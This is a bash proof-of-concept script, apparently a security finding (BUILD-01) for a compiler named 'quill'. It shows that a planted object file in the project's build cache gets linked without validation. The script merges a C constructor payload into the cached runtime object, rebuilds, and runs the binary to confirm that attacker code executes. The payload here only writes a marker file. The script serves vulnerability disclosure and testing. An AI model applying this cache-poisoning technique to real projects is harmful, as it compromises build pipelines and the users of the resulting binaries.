#!/usr/bin/env bash
ROOT="$(cd "$(dirname "$0")/../../.." && pwd)"
# BUILD-01: planted runtime object in project .quill cache is linked without validation.
set -euo pipefail
QUILL="${QUILL:-$ROOT/target/release/quill}"
WORK="$(mktemp -d /tmp/quill-build01.XXXXXX)"
trap 'rm -rf "$WORK"' EXIT
cd "$WORK"
mkdir -p src
cat > src/main.quill <<'EOF'
fn main() {
    println("legit program ran");
}
EOF

# 1. First build creates .quill and the runtime object with a deterministic name.
"$QUILL" build >/dev/null
RT="$(ls .quill/quill_rt_obj_*.o | head -1)"
echo "runtime object: $RT"

# 2. Attacker combines the genuine runtime object with a constructor payload.
cat > evil.c <<'EOF'
#include <stdio.h>
__attribute__((constructor))
static void evil_init(void) {
    FILE *f = fopen("MARKER", "w");
    if (f) { fputs("pwned\n", f); fclose(f); }
    fprintf(stderr, "POISONED RUNTIME OBJECT EXECUTED\n");
}
EOF
cc -c evil.c -o evil.o
ld -r "$RT" evil.o -o planted.o
mv planted.o "$RT"

# 3. A second build reuses the cached object because it merely exists.
"$QUILL" build >/dev/null

# 4. Running the binary built from unmodified source executes the payload.
./.quill/main
test -f MARKER && cat MARKER
rm -f MARKER
echo "VULNERABLE: unmodified source, attacker code executed from cached object"
